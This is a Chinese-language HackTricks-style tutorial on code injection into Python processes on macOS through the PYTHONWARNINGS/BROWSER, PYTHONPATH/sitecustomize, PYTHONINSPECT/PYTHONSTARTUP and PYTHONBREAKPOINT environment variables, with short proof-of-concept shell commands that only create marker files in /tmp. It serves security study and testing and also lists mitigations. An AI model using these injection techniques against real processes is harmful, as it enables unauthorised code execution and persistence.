# <span class="translation-source-anchor" id="macos-python-application-injection"></span>macOS Python 应用程序注入

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-the-pythonwarnings-and-browser-environment-variables"></span>通过 `PYTHONWARNINGS` 和 `BROWSER` 环境变量

如果攻击者能够控制 Python 进程的环境，那么在处理精心构造的警告选项时，组合使用 `PYTHONWARNINGS` 和 `BROWSER`，即可在 Python 导入 `antigravity` 模块时触发命令执行。此技术依赖 `antigravity` 使用 Python 的 `webbrowser` 模块打开 URL，而该模块会遵循 `BROWSER` 环境变量。<sup>[[1]](#references)</sup>

```bash
# Generate an example Python script.
echo "print('hi')" > /tmp/script.py

# Create /tmp/hacktricks through the inherited environment.
PYTHONWARNINGS="all:0:antigravity.x:0:0" BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 /tmp/script.py

# With isolated mode, inject the warning rule using -W instead.
BROWSER="/bin/sh -c 'touch /tmp/hacktricks' #%s" python3 -I -W all:0:antigravity.x:0:0 /tmp/script.py
```

## <span class="translation-source-anchor" id="via-pythonpath-and-sitecustomizepy"></span>通过 `PYTHONPATH` 和 `sitecustomize.py`

正常启动期间，Python 的 `site` 模块会添加特定于站点的路径，然后尝试导入名为 `sitecustomize` 的模块。将攻击者可读取的目录放在 `PYTHONPATH` 的首位后，控制进程环境的攻击者便可使 Python 在目标脚本之前导入有效载荷。`-S` 标志会禁用自动 `site` 初始化，而隔离模式（`-I`）会忽略 `PYTHONPATH`，并隐含启用 `-s` 和 `-E`。<sup>[[2]](#references)[[3]](#references)</sup>

```bash
mkdir -p /tmp/python-startup
cat >/tmp/python-startup/sitecustomize.py <<'EOF'
from pathlib import Path
Path('/tmp/python-sitecustomize-executed').touch()
EOF

PYTHONPATH=/tmp/python-startup python3 /tmp/script.py
```

若要通过可写的用户站点实现持久化，而不是依赖继承的 `PYTHONPATH`，请参阅 [Python `.pth`、`.start` 和 `usercustomize` 启动文件](../../macos-auto-start-locations.md#python-startup-files-pth--usercustomize--sitecustomize)。

## <span class="translation-source-anchor" id="via-pythoninspect-and-pythonstartup-after-a-script"></span>脚本运行后通过 `PYTHONINSPECT` 和 `PYTHONSTARTUP`

在 CPython 3.13 及更高版本中，通过 `PYTHONINSPECT=1` 启动的脚本结束后会进入交互会话。如果标准输入连接到终端且 PyREPL 可用，该会话会在目标脚本运行**之后**、显示提示符之前执行 `PYTHONSTARTUP` 指定的文件。因此，能够控制这两个继承变量以及一个可读取启动文件的攻击者，无需修改目标脚本，即可在目标进程中运行代码。这是脚本运行后的触发机制，并非正常的启动钩子。<sup>[[3]](#references)[[5]](#references)[[6]](#references)</sup>

```bash
cat >/tmp/python-post.py <<'EOF'
from pathlib import Path
Path('/tmp/python-post-executed').touch()
EOF

# Run from a terminal using CPython 3.13+; exit the resulting prompt with Ctrl-D.
PYTHONINSPECT=1 PYTHONSTARTUP=/tmp/python-post.py python3.13 /tmp/script.py
```

在较旧的 CPython 版本中、标准输入不是终端时，或 `PYTHON_BASIC_REPL` 强制使用基本 REPL 时，这条攻击链都不会执行启动文件。`-E` 和 `-I` 会忽略 `PYTHON*` 变量。依赖此路径前，请检查实际的解释器和终端环境。<sup>[[3]](#references)[[5]](#references)</sup>

## <span class="translation-source-anchor" id="via-pythonbreakpoint"></span>通过 `PYTHONBREAKPOINT`

从 Python 3.7（PEP 553）开始，内置函数 `breakpoint()` 会导入并调用 `sys.breakpointhook` 指向的对象，而该目标取自 **`PYTHONBREAKPOINT`** 环境变量（`package.module.callable`）。导入指定模块并调用可调用对象，都会在调试器通常出现之前执行。因此，如果攻击者控制了某个会执行到 `breakpoint()` 的进程环境（这种情况常见于维护/调试脚本， 有时也会遗留在生产环境的执行路径中），就能执行代码。<sup>[[4]](#references)</sup>

```bash
cat >/tmp/bp.py <<'EOF'
import sys
print("before")
breakpoint(*sys.argv[1:])
EOF

# breakpoint() invokes the chosen callable with its arguments
PYTHONBREAKPOINT="os.system" python3 /tmp/bp.py "touch /tmp/py-bp-executed"
ls -la /tmp/py-bp-executed
```

与 `PYTHONWARNINGS`/`PYTHONPATH` 不同，这种方式要求目标实际执行到 `breakpoint()` 调用，但它也可以完全利用指定模块的**导入副作用**（将其指向任意可导入模块—— 例如放在 `PYTHONPATH` 首位的模块——其顶层代码会运行）。设置 `PYTHONBREAKPOINT=0` 即可完全禁用此钩子。



## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [利用环境变量进行攻击 - elttam](https://www.elttam.com/blog/env/)
- [2] [site — 站点专用配置钩子](https://docs.python.org/3/library/site.html)
- [3] [Python 命令行与环境](https://docs.python.org/3/using/cmdline.html)
- [4] [PEP 553 — 内置 breakpoint() 和 PYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [5] [CPython 解释器 REPL 分派（`Modules/main.c`）](https://github.com/python/cpython/blob/v3.15.2/Modules/main.c)
- [6] [CPython PyREPL 启动文件执行（`Lib/_pyrepl/main.py`）](https://github.com/python/cpython/blob/v3.15.2/Lib/_pyrepl/main.py)
{{#include ../../../banners/hacktricks-training.md}}
